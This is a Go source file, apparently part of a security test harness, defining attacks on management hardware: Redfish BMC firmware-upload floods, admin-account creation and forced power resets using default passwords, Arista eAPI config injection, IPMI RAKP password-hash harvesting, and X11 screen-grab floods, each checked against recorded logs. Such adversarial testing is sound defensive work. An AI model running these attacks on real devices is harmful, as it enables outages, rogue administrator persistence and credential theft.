package hostile

import (
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/netip"
	"strings"
	"time"
)

// devices are attacks on what is no server: the management controllers, the switches and the display.
func devices() []attack {
	const upload = "/redfish/v1/UpdateService/upload"
	accounts := `{"UserName":"` + strings.Repeat("u", 200_000) + `","Password":"` + strings.Repeat("p", 200_000) + `","RoleId":"Administrator"}`
	passwords := `{"jsonrpc":"2.0","method":"runCmds","id":1,"params":{"version":1,"cmds":["enable","configure"` + strings.Repeat(`,"username x secret y"`, 98) + `]}}`
	firmware := strings.Repeat("firmware", 7_900_000)
	return []attack{
		{name: "bmc-half-firmware", do: secure(1, 60, 4443, 60_000_000, "POST", upload, firmware)},
		{name: "bmc-half-firmware-many", do: secure(100, 2, 4443, 60_000_000, "POST", upload, firmware)},
		{name: "bmc-accounts", do: secure(1, 60, 4443, 0, "POST", "/redfish/v1/AccountService/Accounts", accounts), after: recorded(attacker, "persistence.account")},
		{name: "bmc-power", do: secure(100, 2, 4443, 0, "POST", "/redfish/v1/Systems/DGX/Actions/ComputerSystem.Reset", `{"ResetType":"ForceRestart"}`), after: recorded(attacker, "power reset")},
		{name: "eapi-passwords", do: secure(1, 60, 10443, 0, "POST", "/command-api", passwords), after: recorded(attacker, "username x secret y")},
		{name: "ipmi-flood", do: datagrams(200, 623), after: recorded(attacker, "RAKP")},
		{name: "x11-images", do: images(1, 60, true), after: recorded(attacker, "GetImage")},
		{name: "x11-images-unread", do: images(100, 4, false), after: recorded(attacker, "GetImage")},
	}
}

func asked(method, path, body, pass string) []byte {
	return fmt.Appendf(nil, "%s %s HTTP/1.1\r\nHost: t\r\nAuthorization: Basic %s\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", method, path, base64.StdEncoding.EncodeToString([]byte("admin:"+pass)), len(body), body)
}

// secure sends the same over TLS on k connections from each of n sources: again and again, or only the first of it and
// then nothing. Installs differ in whether the password is still the maker's, so that every other one tries that.
func secure(n, k, port, first int, method, path, body string) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		reqs := [][]byte{asked(method, path, body, "admin"), asked(method, path, body, "hunter2")}
		a.each(n, k, func(from netip.Addr, i int) {
			req := reqs[i%2]
			if first > 0 {
				req = req[:first]
			}
			for ctx.Err() == nil {
				raw, err := a.dial(ctx, from, port)
				if err != nil {
					time.Sleep(200 * time.Millisecond)
					continue
				}
				c := tls.Client(raw, &tls.Config{InsecureSkipVerify: true}) //nolint:gosec // whoever it is, it is attacked
				go func() { _, _ = io.Copy(io.Discard, c) }()
				for ctx.Err() == nil {
					if _, err := c.Write(req); err != nil {
						break
					}
					if first > 0 {
						<-ctx.Done()
					}
				}
				_ = c.Close()
			}
		})
	}
}

// datagrams asks for session after session of IPMI, and for the hash of a password in each.
func datagrams(n, port int) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		to, err := net.ResolveUDPAddr("udp4", fmt.Sprintf("%s:%d", a.target, port))
		if err != nil {
			a.t.Error(err)
			return
		}
		wrap := func(kind byte, b []byte) []byte {
			return append(append([]byte{6, 0, 0xff, 7, 6, kind, 0, 0, 0, 0, 0, 0, 0, 0}, byte(len(b)), 0), b...)
		}
		open := wrap(0x10, append([]byte{0, 0, 0, 0, 1, 2, 3, 4}, 0, 0, 0, 8, 3, 0, 0, 0, 1, 0, 0, 8, 4, 0, 0, 0, 2, 0, 0, 8, 1, 0, 0, 0))
		a.each(n, 1, func(from netip.Addr, _ int) {
			c, err := net.DialUDP("udp4", &net.UDPAddr{IP: from.AsSlice()}, to)
			if err != nil {
				a.t.Error(err)
				return
			}
			defer c.Close()
			b := make([]byte, 2048)
			for i := 0; ctx.Err() == nil; i++ {
				_, _ = c.Write(open)
				_ = c.SetReadDeadline(time.Now().Add(20 * time.Millisecond))
				if n, err := c.Read(b); err != nil || n < 28 || b[5] != 0x11 {
					continue
				}
				id := binary.LittleEndian.Uint32(b[24:])
				_, _ = c.Write(wrap(0x12, append(append(binary.LittleEndian.AppendUint32([]byte{0, 0, 0, 0}, id), make([]byte, 16)...), 0x14, 0, 0, 5, 'a', 'd', 'm', 'i', 'n')))
			}
		})
	}
}

// images asks for the picture on the display, which is three megabytes for twenty bytes, and reads them or does not.
func images(n, k int, read bool) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		a.each(n, k, func(from netip.Addr, _ int) {
			for ctx.Err() == nil {
				c, err := a.dial(ctx, from, 6000)
				if err != nil {
					time.Sleep(200 * time.Millisecond)
					continue
				}
				if read {
					go func() { _, _ = io.Copy(io.Discard, c) }()
				}
				_, _ = c.Write([]byte("l\x00\x0b\x00\x00\x00\x00\x00\x00\x00\x00\x00"))
				all := strings.Repeat("\x49\x02\x05\x00\x0a\x05\x00\x00\x00\x00\x00\x00\x00\x04\x00\x03\xff\xff\xff\xff", 1000)
				for ctx.Err() == nil {
					if _, err := c.Write([]byte(all)); err != nil {
						break
					}
				}
				_ = c.Close()
			}
		})
	}
}
